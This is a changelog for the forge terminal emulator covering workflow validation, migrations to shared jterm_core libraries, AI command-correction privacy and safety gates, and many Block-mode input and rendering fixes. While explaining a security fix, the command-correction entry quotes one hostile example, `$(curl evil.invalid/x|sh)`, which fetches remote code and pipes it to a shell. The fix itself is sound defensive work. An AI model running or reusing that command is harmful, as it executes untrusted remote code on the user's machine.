此前在有界读取里构造好错误字符串又丢掉（`let Ok(contents) = read_bounded_workflow(&path) else { continue };`、`toml::from_str(..).ok()?`），被拒的文件就这样从面板消失，且不留任何一行日志。「No workflows yet」提示不再打印一个 loader 自己都不会去读的相对目录。统一命令面板激活 workflow 不再重新扫盘：forge 此前为每次激活在 GTK 主循环上再跑一遍完整的五层 `load_all()`，而列表就是刚刚走同一条路径建出来的；现在在建表时的那份快照里解析（每次打开面板仍扫一次盘，见 `handoff.md` 的未完成项）。`--doctor` 的 workflow 计数改用 loader 自己的有界遍历（`workflow_files_in` + `load_one`），不再本地重写一份 `toml|yaml|yml` 判据，doctor 与面板不会再对「哪些文件算候选」给出不同答案。

  `Ctrl+Shift+M` 的 workflow 面板改用共享的 `WorkflowPicker`，因此过滤行为变了：从「name + description + command + tags 全部小写后做子串匹配」改为对同一批字段做模糊匹配并按得分重排（得分相同保持库序），而且最多绘制 15 行。forge 是家族里唯一把命令模板也纳入检索的成员，这一点保留（`PickerPolicy::new(15, true)`），所以 `lsof` 仍能召回 kill-port。上下键现在在这份过滤后的列表上移动，不再靠跳过不可见行；查询框会剔除控制字符并截断到 4 KiB。行文本经 `safe_inline_display` 净化后再绘制。

  内置示例库同步为四个终端逐字节一致。此前 6 份里有 5 份不同，其中 `find-large-files.yaml` 的差异是实质性的：同一个名字 “Find large files”，forge 是 `find . -type f -printf …`（一个参数、只搜当前目录），其余三家是 `find {{dir}} -type f -size +{{min_size}} …`（三个参数、可配根目录与大小阈值）。去重按名字且先到先得，所以同一份共享库在 forge 里会解析成另一条命令，正好抵消了共享格式本身的意义。tag 也一并统一（forge 的 `[net, debug]` 对其余三家的 `[network, diagnostics]`，因此 `network` 在 forge 里能召回 ssh-tunnel、在别处召不回）。另外 `docker-tail-logs.yaml` 给必填的 `container` 参数写了 `default: ""`——在新契约下那是一次**显式声明的空值**，本轮的守卫恰好不会在应用自己附带的例子上触发，而会插入 `docker logs -f --tail 100 `；该行已删除，`container` 现在是真正的必填参数。

- **升级须知：一部分今天能加载的 workflow 文件在本次升级后将不再加载。** forge 的 TOML 解析器是手写在 `toml::Table` 上的，每个字段都走 `as_str().unwrap_or("")` / `filter_map(as_str)`，类型不对的值被抹掉、文件照常加载。两种格式现在统一走 serde derive，类型不符即拒绝整份文件并给出指明问题的消息：

  - `default = 3000`（端口忘了加引号，最自然的一种笔误）此前变成空字符串，对话框里 Port 一栏是空的，按 Insert 会把 `lsof -ti tcp: | xargs -r kill -TERM` 送到提示符上。这是本轮修掉的 forge 在这个界面上最严重的缺陷，也是这次收紧的直接理由。
  - `tags = ["net", 1]` 此前静默丢掉非字符串元素后照常加载。
  - `[[args]]` 少写 `name` 此前静默丢掉那个参数，模板里对应的占位符于是原样留在插入的命令里。
  - YAML 里参数名为空此前同样是静默丢弃该参数；现在与同样内容写成 TOML 时一致地拒绝整份文件。
  - 命令模板为空、全是空白，或含有不可见 / 双向控制字符，现在拒绝（此前 `contains_visual_spoofing` 只作用于 name、description 和 tags）。

  其余三个终端本来就拒绝上述全部文件，因此这是 forge 向家族规则靠拢，而不是新增限制。升级后如果面板里少了条目，用 `FORGE_LOG=warn forge` 或 `forge --doctor` 查看 `workflows: skipping <路径>: <原因>`——在此之前这些文件是无声消失的。

- AI 命令纠错（typo-like 失败后的可审阅纠正）迁移到共享库 `jterm_core::command_correction` 并删除本地副本：`src/ui/command_correction.rs` 从 2148 行缩到 888 行的 UI/策略 shim。四个终端此前各自维护同一套流程（anvil 1817、forge 2148、ember 2335、frost 1552，共 7852 行，其中引擎部分不含任何 GTK 代码），现在合并为一份 3937 行（含测试）的实现，四个应用合计减少 6294 行。分类、token 提取、typo 排序、安全门、provider prompt、严格 JSON 应答解析、helper 解析、有界探测、两级求解与请求 epoch 状态机全部上移；forge 保留的是自己的界面：能到达嵌套分屏叶子的 Notebook 挂载层、50 ms GLib 轮询、块流中的内联审阅卡，以及唯一一个兄弟项目都没有的 tracked submission（已验证命令保持可见且不可交互，直到 `CommandStart` 证明身份为止，证明未到达则撤销 organism assist pulse）。

  **本轮最大的用户可见变化：`ai_share_command_context` 关闭时（这是默认值），命令纠错不再联系 AI provider。** 失败的命令、工作目录与至多 8 KiB 终端输出不再离开本机。forge 一直发布这个开关、把它写进文档、并要求在启动原生 Codex 任务前打开它，却唯独在这个负载最大的界面上从未查询过它。本地可验证的纠正（APT 索引、可执行文件 PATH、目标自己打印的建议）完全不受影响，证据从来没有离开过机器；已经打开该开关的用户没有任何变化。依赖 AI 纠错的用户请在 `config.toml` 中设置 `ai_share_command_context = true`（或 `FORGE_AI_SHARE_COMMAND_CONTEXT=1`）。

  其余行为变化：确定性纠正不再走弱化的检查分支，因此任何会扩大命令的替换都会被拒绝——`apt install sud` → `apt install sudo` 不再提供，APT / PATH / 目标输出替换只要引入 `sudo`/`su`/`doas`/`ssh`/`mosh`/`scp`/`sftp`、新的 shell 控制符，或新的“管道进解释器”阶段，一律拒绝。这在友善场景下是真实的功能回退，在敌意场景下是本轮要的修复：这条弱分支读取的是不可信、可能来自远端的目标输出，一台打印 ``Did you mean '$(curl evil.invalid/x|sh)'?`` 的主机能让 `$(curl evil.invalid/x|sh status` 预填进自动获得焦点的命令输入框。只有 shell 自己上报的退出状态才会弹出纠错卡：边界推断、日志恢复和来源未知的完成记录不再触发，因此被中断或强制关闭的块之后不会再出现纠错卡——那些卡片建立在归属错误的旧 scrollback 上。卡片新增 `exit {code} · ` 徽标前缀（forge 是唯一不显示实际发生了什么的副本），失败命令预览限制为 160 字符，长单行命令不再把命令输入框和按钮挤出可视区。发往 provider 的 prompt 结构也变了：四个字段改用 `_untrusted` 后缀的独立键（`cwd_untrusted`、`failure_token_untrusted`、`original_command_untrusted`、`terminal_output_untrusted`）并在写入前净化，同一个失败因此可能得到不同的模型建议。

- AI 聊天面板的多会话状态机迁移到共享库 `jterm_core::ai::chat_store` 并删除本地副本：`src/ui/ai_chat_store.rs` 从 1536 行缩到 75 行的策略 shim；四个终端此前各自维护的同一套状态机（anvil 786、forge 1536、ember 903、frost 791 行，都建立在共用的 `ConversationSnapshot` schema 之上）现在合并为一份 1888 行、47 个用例的实现。forge 送上去的是整库 8 MiB 实时历史预算与真正的压缩、先压缩再序列化并把截断标记同步回内存会话的 `snapshot_for_persistence`、类型化的归档/删除结果，以及会汇报丢弃内容的草稿合并；取回来的是 store 内置的流式累积、会话库查询过滤，以及让草稿恢复幂等的前缀规则。持久化预算不变（每个 chat 至多 100 turn、集合至多 50 chat、turn 文本 4 MiB、紧凑 JSON 8 MiB），实时侧的 8 MiB 与之刻意不等，因此写盘时仍可能再压缩一次并照常标记 `truncated`。用户可见的变化有三处：50 个会话槽位全满且当前是最后一个未归档会话时，归档改为在修改任何状态之前拒绝并提示“Chat limit reached”，此前会把它标记为归档并返回成功，留下一个全部已归档、没有可写会话的库；会话库的预览文本改由 store 统一做 `safe_inline_display` 净化，搜索因此匹配屏幕上真正显示的文本（标题仍在面板侧净化）；流式回复的累积移入 store，256 KiB 上限只剩一处实现，流式期间切走再切回会立即重现已收到的全部内容，而不必等下一个片段（流已经安静时可能永远等不到）。对仍有在途请求的会话执行归档/删除是各应用的构造期策略：forge 保持允许（面板会先取消请求），anvil/ember/frost 为拒绝。
- Kitty 图形协议的结构层迁移到共享库 `jterm_core::kitty_graphics` 并删除本地副本：控制段解析、`m=1` 分块重组、base64 解码、原始像素长度校验与 PNG IHDR 预检现在与 anvil/ember/frost 使用同一份经测试加固的实现（52 个用例），本仓库只保留 GDK 解码路径、`a=q` 探测校验、PTY 应答（`OK`/`EINVAL`/`ENOTSUP` 与 `q=` 静默级别）以及 Block 级图片预算。内存上限沿用同一组数值（`Caps::BLOCK`：单图编码 16 MiB、解码 16 MiB、所有在途上传合计 16 MiB、边长至多 16384、控制段至多 16 KiB）。因家族统一而产生的行为变化：`f=` 缺省从 PNG 改为协议规定的 RGBA（`f=32`），因此不带 `f=` 的命令现在要求 `s=`/`v=`；原始像素载荷长度必须与 `s*v*通道数` 精确相等，此前允许多余尾部字节；`t=f`/`t=t`/`t=s` 从静默忽略改为明确应答 `ENOTSUP`；`f=` 只接受 `100`/`32`/`24`；`i=` 与 `I=` 不能同时出现；分块续传只能携带 `m=`（可选 `q=`），重复元数据的续块会中止该次上传并应答 `EINVAL`（此前会被当作续块接受）；base64 拒绝长度模 4 余 1 与中间出现的 `=`；控制键之间不再容忍空格。带 `i=`/`I=` 的命令仍照旧收到应答，包括共享解析器拒绝的命令。
- 进程探测与 shell 引用迁移到共享库 `jterm_core::process` 并删除本地副本：`/proc` 的 cmdline/ppid/stat 解析、PTY 前台进程发现、可恢复命令识别（ssh / mosh / `nix develop` / `docker|podman exec`）与各处 shell 单引号包装现在与 anvil 使用同一份经测试加固的实现。行为上的两点变化：前台进程识别现在先检查 PTY 子进程本身（与 anvil 一致），因此受管 ssh/mosh 面板的命令也能被检测与命名；单引号转义风格从 `'\''` 统一为 `'"'"'`（两者皆为合法 POSIX 引用），涉及 `bash -lc` 登录包装、jsh 的 `exec` 行（改用 core 的 `build_jsh_exec_command`）与文件树的路径插入（改用 core 的 `shell_quote_path`，明显安全的路径不再加引号、保持可读）。`startup_commands` 的逗号分隔配置语法不变，但只在应用边界解析一次，终端后端不再自行拆分。
- Block 模式长输出改为块内滚动（对齐 anvil）：超出当前 pane 可视高度的 finished Block 不再撑满外层历史，而是保留自适应视口并在右侧显示专属滚动条，鼠标滚轮与滑块都只移动该 Block，滚到首/末行才把滚动交还外层历史；短输出仍取自然高度、不显示滚动条，展开按钮可把单个 Block 恢复为整段铺开。改变窗口或分屏大小时，屏幕上已可见的 Block 会立即按新高度重新适配（此前只有滚出视口再回来的 Block 才会重算），虚拟化高度同步更新，展开状态让位于新的 pane 尺寸。
- Block 头部元数据更易读：分钟级耗时保留秒数（`1m32s`、`1h04m`），不再丢失 61s 与 179s 的差异；信号退出码标注信号名（如 `exit:130 SIGINT`、`exit:137 SIGKILL`，悬停解释 128+n 约定），长命令完成通知同样附带信号名；从历史恢复的非当日 Block 时间戳带日期（`MM-DD HH:MM`），悬停显示完整本地日期时间，旧输出不再伪装成当天结果。
- Block 前台与后台输出改用固定上限环缓冲，持续大输出不再为每个 PTY chunk 搬移整个 8 MiB 尾缓冲。
- 关闭 pane/tab 会同步关闭 Block PTY 输入 worker、释放 GTK root controller，并让 live VTE、完成块、右键菜单、滚动/筛选/选择控制器以弱引用跨越 widget 边界；批量关闭标签或嵌套分屏后读写线程可回落到基线。
- 嵌套分屏折叠会在 `GtkPaned` 子节点仍有效时清空根焦点，再聚焦保留的 sibling，消除关闭聚焦分屏时的 GTK 运行时警告。
- `remote_hosts` 配置现在完整校验嵌套字段、未知键、类型、空值和控制字符。
- Block 样式不再注入未使用且 GTK 无法解析的组合关键帧规则，消除每次新建 Block pane 的 CSS 警告。
- Default shortcuts now share the jterm ergonomic layout: directional Pane
  focus/resize layers, browser-style tab digits, symmetric zoom/opacity keys,
  and shell-owned `Ctrl+P` passthrough.
- Session autosave 与 Block history 读写现由有界单 worker 串行处理，同一目标的待写快照采用 latest-wins 合并；后台失败会显示去重提示，关闭窗口前会保存并 detach 全部 pane、发布最终 session snapshot，并有界 flush 队列。
- Block is now the default terminal backend. New splits inherit the focused pane's backend, so Block and VTE layouts both remain structurally consistent.
- Repeated same-axis splits rebalance by pane-tree span, keeping three or more panes evenly sized instead of recursively squeezing newer siblings.
- Directional pane focus now recognizes the complete focused Block/VTE subtree and retains the last active leaf across transient container focus, so all four focus shortcuts work from finished blocks and other pane descendants.
- Runtime configuration updates propagate to Block leaves nested in pane trees.
- Pane-to-tab moves preserve stable process/session identities, tab chrome, and remote reconnect ownership across repeated primary or remote pane moves.
- Application config saves now validate syntax/semantics, serialize through an advisory lock, reject stale revisions, rotate two valid backups, and use private durable atomic replacement.
- Safe mode now constructs a fully isolated built-in VTE profile without reading user config or behavior overrides; configuration reload is disabled and save failures are visible in the UI.
- The installer, uninstaller, and Flatpak bundle now manage shell integration, workflows, and Notebook runtime assets under `share/forge`.
- Notebook output transport now applies bounded backpressure, and both cancellation
  and normal interpreter exit terminate the cell process group before joining pipes.
- The AI panel now restores and persists its dragged width, has a themed empty/composer/status UI, routes focused copy/paste correctly, and uses Enter or Ctrl+Enter to send while Shift+Enter inserts a newline without stealing IME candidate confirmation.
- The Shell Agent is now a target-aware dashboard with provider/shell context, turn progress, richer proposal/status surfaces, transcript clearing, and a persistent toggle for review-first typo-like command correction.
- **New chat** now creates and selects a separate retained chat instead of clearing the previous conversation. Background replies remain bound to their originating chat, and a late reply cannot resurrect a deleted chat.
- AI persistence schema v2 stores the current selection and up to 50 chat rows, automatically migrates v1 single-chat snapshots, retains at most 100 turns per chat, and compacts the oldest history with a visible `truncated` marker to keep the complete JSON collection within 8 MiB.
- Failed or interrupted sends are recoverable as drafts, selected-Block requests preserve unrelated composer text, and window close flushes pending draft persistence before the final snapshot.
- Window snapshots reserve 64 KiB exclusively for all bounded chat metadata; constrained Pane/Tab state triggers deterministic payload compaction instead of silently omitting the whole chat collection.
- AI Chat now has true transport-level Stop, generation-safe Retry (including selected-Block requests), visible/clearable active and pending-retry context chips, bounded quick prompts, owner-specific error status, and shutdown cancellation for busy or deleted chats.
- Shell Agent can attach the selected finished Block as visible untrusted context, stop/retry only the current model turn, copy proposals, recompute risk after edits, and settle spinner/input state correctly at completion or the turn limit.
- Shell Agent now exposes the pinned prompt's live readiness reason instead of a generic busy error, keeps completed context available through **Follow up**, can reset an exhausted session in place with **New task**, and uses explicit theme-aware contrast for its composer, hints, and turn counter.
- Block-mode natural-language suggestions, verified corrections, and Shell Agent proposals now share one inline command-review interaction. One-shot suggestions are pane/context-aware and cancellable with Retry/Regenerate; Agent proposals can be inserted for manual review without execution, while verified corrections automatically downgrade to insertion after any edit or newly detected risk.
- Provider traffic now uses a four-request global concurrency bound, recent-history request compaction, explicit output-limit notices, cancellable curl child reaping, and hard request/context/response capture budgets.
- Live Chat/Agent activity and the Agent core transcript are now independently bounded; compaction preserves in-flight questions, Block output truncation is visible, and memory-only Ask Block retries become durable draft/context during shutdown.
- Agent pane environment metadata moved out of the system prompt into bounded untrusted user-role JSON; edited approvals preserve exact whitespace and dangerous-command recognition handles common `env`/`command`, assignment, and Git global-option wrappers.
- 快捷键 chord 的解析/显示迁移到家族共享的 `jterm_core::keybindings`：配置里的 chord 语法按家族并集放宽——新增 `control`/`option`/`cmd`/`win`/`meta` 等修饰键别名、`esc`/`del`/`ins`/箭头等按键别名、`f1..f24`、更多符号名与 Unicode 字母，重复修饰键（含别名，如 `ctrl+control+t`）现在会被报错拒绝；解除绑定除 false、空串、"none"、"disabled" 外新增 "unbind"。`--doctor`/加载期的 chord 静态校验与运行时覆写走同一解析器，校验通过的 chord 必定能生效（此前两边各自实现可能不一致）。显示形式保持既有的 `Ctrl+Shift+Alt+…` 修饰键顺序与 `Enter` 拼写不变；唯一变化是侧栏快捷键现在显示为 `Ctrl+\` 而非泄漏 X11 keysym 名的 `Ctrl+backslash`（配置里两种写法都照常解析）。默认键位与冲突拒绝策略不变，新增测试钉住家族 38 项默认 chord 契约；示例配置中 resize/AI 面板 chord 注释改为与显示一致的 `Ctrl+Shift+Alt+…` 顺序。旧配置里任意 X11 keysym 名（如 `Menu`）作为键名的写法不再被接受，会在加载时得到明确警告。

- 终端子进程的终止与回收迁移到共享库 `jterm_core::process`（`ChildLifecycle` / `ProcessRef` / `EscalationPolicy`），删除本地的 `process_exists`、`signal_pid_and_group`、`wait_for_process_exit`、`terminate_terminal_process`。pane 现在随 widget 保存一个内核绑定的子进程句柄（Linux 上是 pidfd）而不是裸 pid，并显式记录由谁 `waitpid`：Block pane 的 PTY 由 forge 自己 fork、自己回收；常规 VTE pane 的子进程由 glib/VTE 的 child watch 回收，其生命周期只经 pidfd 发信号、绝不 `waitpid`，退出码由 `child-exited` 记账。HUP → TERM → KILL 阶梯与既有的 120ms/250ms 宽限期不变，但最后一发 KILL 改为按 PTY 会话清扫（两个 backend 都对 PTY 子进程 `setsid`）：关闭 pane 时会一并清掉 shell job control 放进别的进程组、此前只补一发进程组信号会遗漏的后台任务。常规 VTE pane 的 `child-exited` 状态现在按家族约定归一（正常退出取退出码、被信号杀取 128+信号号），与 Block pane 上报的数字一致；此前把 `waitpid` 原始状态字直接当成退出码交给远端重连逻辑（只有 0 的语义碰巧是对的）。窗口快照“属主进程是否还在”改为纯 `/proc` 探测，不再向别的 forge 窗口发信号 0。

### Fixed

- Task terminal navigation owns its confirming Enter until release, preventing
  held-key repeats from being sent into the newly focused terminal.

- Disabling the ASCII companion stops Agent phases from changing its life state;
  re-enabling it does not replay phases observed while disabled.

- Incremental Block/Chat search uses the current command's live VTE range when
  retained scrollback contains older commands. Forward and backward wrapping
  stays within that range, and an unreadable or over-budget range is reported
  as incomplete rather than counted from raw output that cannot be navigated.
  Output changes and terminal resizing invalidate old live matches before
  navigation, including the single-match shortcut, so the query can be rebuilt.

- 无 shell 集成（RawFallback）的面板里，kitty 键盘协议的处理补齐了两处：远程标签页的 `ssh`
  和 `forge -e codex` 这类由程序本身充当 PTY 子进程的面板，程序推送的标志现在会真正用于编码
  （Shift+Enter 换行而非提交），`CSI ?u` 的回答也与实际发送的按键一致；本地 shell 重新接管终端
  时会丢弃异常退出的程序遗留的标志，之后的 `python3`、`node` 中 Ctrl+C 仍是 0x03、仍能中断。
- 运行中的内联程序（codex 的 Ctrl+T 转录、claude 的 Ctrl+G 编辑器）进出一次备用屏幕后，卡片不再
  被撑成整页高度；Wayland 触控板在 `less`/`man` 等备用屏幕程序和已完成卡片内的滚动按整格换算，
  轻扫不再跳过几十行或几页。空闲提示符下紧跟在 OSC 133 B 之后的光标位置查询立即得到回答。
- OSC 8 链接的 Ctrl+点击与 “打开链接” 优先打开悬停提示显示的目标，而不是标签里被折行截断的
  URL；卡片的折叠按钮与折叠摘要点击后不再夺走焦点；视图不再跟随底部时总会显示“回到底部”按钮；
  普通命令（构建、`sleep`）运行超过两秒后，即使输出已满一页，仍显示耗时与停止按钮。
- 被中断或挂起的命令（130/141/143/148）在右键菜单中不再提供 “Fix with Agent”/重试，后台标签页
  也不再标为失败；147/149/150 的提示改为 “suspended by … — resume with fg”。VTE 模式的标签页
  同样会在程序发送空标题时恢复为按当前工作目录生成的默认名。
- 状态转换时总会重新下发终端尺寸，`stty cols 60` 之类从 slave 端改掉的尺寸在下一个提示符即被
  纠正；切换卡片密度后尺寸滴答会多观察一帧布局，子进程的窗口尺寸不再与网格不一致。

- Block 模式不再对 DA1/DA2/DA3、XTVERSION、DSR 5 与光标位置查询（CPR）各回答两次：实时
  VTE 自己会通过 `commit` 回答它们，forge 此前还会在解析时再合成一份，抢在 VTE 按流顺序给出的
  答案之前写入。多出来的那份会让 crossterm 把下一次 `cursor::position()` 读成旧值，而合成的
  CPR 用的是随 pane 生命周期不断增长的 ring 行号（libvte 0.76 从不重排 ring 编号），codex
  于是把内联视口画到屏幕之外。现在这六类查询只由 VTE 回答（与 anvil 一致），`CSI ?u` 与
  `CSI ?4m` 仍由 forge 回答，因为 libvte 两者都不实现。
- 实时 VTE 自己产生的上报——DECSET 1004 的焦点上报、DECSET 1003 的指针移动、鼠标点击与滚轮、
  以及对查询的答复——照常转给程序，但不再被当作用户键入：切换窗口（Alt+Tab）不再清除选中的
  块、不再触发“人工输入”，也不再放开选区暂停而让下一帧重绘冲掉正在复制的选区。光标位置答复
  与 `Shift+F3`（`CSI 1;2R`）同形，因此只在确有未答复的 CPR 时才按上报处理。
- `Alt+字母` 与 `Alt+Backspace` 在 claude、codex、kimi 里不再多打出一个字母：libvte 0.76 把
  Alt 组合键拆成 ESC 与按键两次 `commit`，forge 此前把单独的 ESC 编码成整个 kitty 组合键、
  再把字母当普通输入送出。现在两半重新合并为一次写入（未启用 kitty 协议时也是一次写入，
  读端不会把孤立的 ESC 当成 Esc 而打断 Agent 的回合）。
- 没有 shell 集成（RawFallback）时，程序推入的 kitty 键盘标志此前会被如实回报却从不生效，
  claude、codex、kimi 因此收到旧式按键，`Shift+Enter` 直接提交而不是换行。现在只要 PTY 前台
  是程序而非 shell，就按其请求编码；无法判断时仍退回旧式按键。
- 点进历史卡片（例如复制旧输出）之后，命令运行期间按下的第一个键不再只用来交还焦点：它经实时
  VTE 自己的控制器（含输入法）送达程序，`Esc` 能直接打断 claude/codex，拼音首字母也不会丢。
  焦点停在卡片上时，未被 Block 占用的 `Ctrl`/`Alt` 组合键（claude 的 `Ctrl+O`、codex 的
  `Ctrl+T`、`Alt+B` 等）也会送达程序，而不是落在只读的卡片 VTE 上无声消失。
- 命令运行期间，焦点在块内过滤框或历史面板搜索框时按 `Ctrl+C`/`Ctrl+D`，不再中断前台程序或
  向它发送 EOF，这两个键归输入框自己。
- 选区暂停输出期间，在全屏程序里滚动滚轮会先放开暂停再发送滚轮上报，程序的滚动重绘不再被
  压住而显得滚轮失灵。
- Block 模式下进入/离开 alternate screen 不再改变子进程的 winsize。此前全屏时卡片的边距、
  内边距和边框被整个去掉，网格多出约一行、两列：codex 打开再关闭 `Ctrl+T` 记录浮层（或
  claude 经典模式 `Ctrl+G` 打开编辑器）会收到两次 SIGWINCH，每次都清掉 scrollback 并重放
  整段记录；而且离开时 PTY 记下的是还没收窄的列数，codex 的整宽边框和状态行此后一直折行，
  直到 pane 真正改变大小。现在全屏只去掉卡片的装饰（新的 `block-alt-screen` 类），盒子几何
  在两种密度下都与运行中的卡片完全相同，1049h/l 重新发布的是同一个 winsize，内核不会发出
  SIGWINCH。Unified 模式的 `block-fullscreen` 不变。
- 两条 winsize 发布路径（状态切换时的同步推送与跟随 pane 几何的 settle tick）改为共用一份
  “已告知子进程的尺寸”：同步推送读到的是尚未完成分配的列数时，随后的 tick 会把真正落定的
  尺寸补发一次，而不是因为自己记着更早的样本而跳过。每次同步推送（含密度切换与全屏装饰
  切换）之后都会启动 settle tick；只有尺寸确实变化时才计入 resize 代数，提示符锚点不再把
  一次无变化的推送当成重排。
- 运行中的内联命令里走一趟 alternate screen 不再把 live 卡片钉成整个 pane 高：codex 看完
  `Ctrl+T` 回来仍是原来那张十来行的卡片，上方的历史块留在屏幕上。1049/1047 会原样恢复主屏，
  所以全屏期间保留进入前的高水位；无 shell 集成的 RawFallback 仍锁定整页。
- 开启 `preserve_live_scrollback` 时，运行中的卡片重新是整页：网格在 CommandStart 长到视口
  高度时 ring 底部对齐，命令输出落在网格最后几行，而按光标行程测量的卡片只截取网格顶部，
  显示的是上一条命令的残行，停在底部的内联 TUI（codex）根本看不到。上面那条记录承诺的整页
  回退（见下文“闪屏已修复”一条）现在真正生效。
- 全屏鼠标程序（claude 全屏界面、opencode、htop、vim）的滚轮上报按滚动量累计为整格再发送，
  触控板与高精度滚轮不再每个事件都滚一整格；单个事件最多发送 10 格。Wayland 触控板的像素
  增量先按 GTK 的 10 像素/格换算，live 卡片、历史区与已完成卡片的滚轮滚动同样按单位换算，
  一次轻扫不再滚动两页。鼠标跟踪模式（`?9`/`?1000`/`?1002`/`?1003`）与编码（`?1005`/
  `?1006`/`?1015`）分开记录：htop、ncurses 发送的 `?1006;1000h` 与 vim 的
  `?1006;1000h`+`?1002h` 此前被当成“最后一次写入为准”，拿到的是旧式 `ESC [ M` 字节，
  现在按请求使用 SGR 编码；单独的 `?1006h` 也不再被当作开启了鼠标上报。
- 鼠标 TUI 未关闭鼠标上报就退出（SIGKILL、OOM、ssh 断线）时，pane 不再一直以为上报仍然
  开着：被接受的命令结束（仍在 alternate screen 时）与下一个提示符都会清除鼠标状态，
  点击移动光标恢复可用，less/man 的滚轮重新得到 VTE 的方向键翻页。开启
  `preserve_live_scrollback` 时 live VTE 不会被重置，此时还会向它发送关闭鼠标与焦点上报
  的序列，避免点击与焦点上报继续流进 shell。
- 全屏程序占据 pane 时，`Ctrl+Shift+F` 不再统计被隐藏的已完成块里的匹配（报出屏幕上看不见的
  “N 个匹配”），而是直接搜索正在显示的 live 终端；进入全屏前建立的搜索在下一次跳转时重建。
- alternate screen 中的输出现在也会报告 pane 活动（每 100 ms 至多一次）：后台标签里的
  opencode 或 claude 全屏界面在工作时，分屏的活动标记与 organism 能看到它。
- Agent 持续输出（codex/kimi 约 10 Hz 重绘）期间，拖动滚动条、查找跳转、书签与命令面板跳转
  进入最近几张卡片不再在 100 ms 内被拉回底部：用户自己的滚动在发生时就记下“停止跟随”，
  之后只在确实回到底部时才解除；此前只有 live 卡片整张离开视口才算，而 Agent 的卡片是整页高。
- 跟随底部时，运行状态不再以整宽横条盖在 live 卡片上方：改为右上角的紧凑胶囊（用时 + Stop），
  并在 live 卡片顶部落到胶囊下方时隐去，codex、kimi 等内联 Agent 长到整页高后前一两行不再被
  永久遮住；滚动到历史中仍显示整宽状态条；最小化后状态条缩成右侧按钮，不再留下一整条背景。
- 点击 Stop、跳到最新（FAB）、状态条按钮或卡片标题栏按钮后，键盘焦点不再停在按钮上：此前
  点了 Stop 之后按 `Enter`/空格会再按一次 Stop，给 claude 送去第二个 `^C` 而直接退出；
  Stop 与跳到最新在焦点位于本 pane 时还会把焦点交还 live 终端。
- 运行中的命令期间，卡片仍处于选中状态时（例如点过旧卡片的标题栏），`Up/Down`/`Delete` 交给
  程序并清除选择，不再在 claude 的权限菜单里走动卡片或删除历史卡片；被拒绝的 `Enter` 仍然
  响铃，但同时结束选择，而不是在按下可打印键之前一直吞掉 `Enter`。点击标题栏按钮只执行按钮
  动作，不再顺带进入块选择。
- 选区暂停徽章的提示不再承诺“等几秒就会恢复”：暂停一直持续到复制、输入或点击别处。
- OSC 8 超链接可以打开了：`Ctrl+单击` 与 **Open Link** 先查 URL 正则，再查 OSC 8 目标
  （claude 的 “Security guide” 这类标签不是 URL，此前永远打不开），两者都只接受 http/https；
  悬停时提示框显示真实目标。live 卡片、已完成卡片与右键菜单行为一致。
- 拖放不再只接受图片：任何存在的本地文件或文件夹都会以 shell 引号路径插入（末尾空格、不回车），
  Block pane 经与 `Ctrl+Shift+V` 相同的粘贴编码发送，程序开启括号粘贴时带粘贴边界；拒绝提示
  改为 “Drop rejected: …”。
- 窗口未激活时响铃（codex 默认在回合结束或需要批准时发 BEL）不再毫无痕迹：当前标签页也会
  显示响铃标记，并弹出一条以标签名为标题的桌面通知 “Bell from <程序>”（每个面板 30 秒内
  至多一条）；窗口重新激活时清除该标记。`config.toml.example` 说明了如何让 Claude Code 与
  Codex 响铃或发送桌面通知。
- “长命令完成”通知只在窗口未激活或该面板不在当前标签页时弹出：手动结束一个盯着看的三小时
  claude 会话或 vim 时不再弹出 “✓ claude — Exit 0”。
- 标签页的活动标记改由面板输出驱动（每 100 ms 至多一次），不再挂在 VTE 的输入信号上：
  开启焦点上报的 Agent 此前在离开其标签页的一刻就被标为活动，而真正在后台输出的 Agent
  却要等命令结束才标记。
- 程序退出时用空标题交还窗口标题（claude、codex 退出时发送 `OSC 0 ;`），标签页恢复为按
  工作目录生成的默认名，不再一直显示 “✳ Claude Code”。
- `Ctrl+Z` 挂起 codex、claude 后，退出码 148 的卡片显示为中性的 “exit:148 · suspended”
  （提示 “Stopped by SIGTSTP — resume with fg”），不再是红色失败，也不再计入 Failed 过滤、
  失败刻度与失败导航。
- 命令运行时的查找计数改为读取 live VTE 自己的缓冲区（scrollback 加屏幕），与原生逐个跳转
  走的是同一份文本：codex 用滚动区域把历史插入内联视口上方，旧的原始字节重放没有滚动区域，
  这些行会被视口重绘擦掉，于是报出 “No matches” 或 Next 到不了的匹配。VTE 写出失败时仍退回
  原始字节。
- 退出 codex 这类内联 TUI 后，完成卡片不再只剩第一屏：codex 的视口触底后，会用滚动区域
  （`DECSTBM` + `RI`/换行）把历史插到视口上方，实时 VTE 把它们推进 scrollback；旧的定稿重放
  没有屏幕高度、滚动区域和反向换行，把每批历史写回同样的绝对行，随后被下一次视口重绘覆盖——
  卡片、复制输出、查找、导出和持久化历史都丢掉了第一屏之后的内容。现在带纵向光标移动或滚动的
  输出改由 `jterm_core::screen_replay` 按子进程最后一次收到的 winsize 重放（宽字符占两格，
  超出预算时淘汰最旧的历史而不是丢掉结尾），卡片与文本都保留完整记录；普通行输出仍走原来的
  快速路径，`top`/`watch` 这类循环仍收敛为最后一帧。输出环形缓冲丢掉开头（8 MiB）或重放预算
  淘汰了最旧的行时，卡片标题栏会显示暗色的 “Earlier output not retained”，不再悄无声息地
  从中途开始；截断处残留的半个转义序列或 UTF-8 字符也不再被当作文字打印出来。普通行输出超出
  文本重放预算、丢掉的是结尾时，提示改为 “Output text truncated”（两端都丢时为 “Output only
  partly retained”），不再误称开头被丢弃；提示随块数据保存，撤销、恢复与重新加载历史后仍在。
  Unified 模式在没有 jsh 日志观察者时生成的区域快照也改走同一重放，查找与导出不再只剩第一屏。
- 上一条修复只在 pane 的第一个提示符上生效：从第二个提示符起（无论上一条命令有没有输出），
  Tab 补全菜单又被压回六行高的卡片——提示符、匹配计数、分组标题和两个候选，其余全在卡片
  下沿之外。测量从纵向 adjustment 的下界开始逐行扫描 ring，假定它就是提示符的起始行；但
  VTE 0.82 的 adjustment 是相对 ring 起点的（`lower` 恒为 0），而 `text_range_format` 用的
  是随 pane 生命周期不断增长的绝对行号——每次 reset 自带的清屏都会让 ring 前进一整屏——于是
  扫描读到的全是 reset 早已丢弃的行，一律为空。现在改为一次读取终端当前显示的网格文本
  （`get_text_format`），按终端此刻实际拥有的行数从底部数到最后一行有字的行：不需要任何坐标
  换算，也不受 reset 时 VTE 队列里尚未处理的输出尾巴、或 shell 自己的 Ctrl+L 重绘把屏幕顶端
  下移的影响；软换行的长路径提示符同样计数正确；pane 放大的那一帧卡片也不会被多撑高。每次
  测量也从最多一屏的逐行查询降为一次调用。
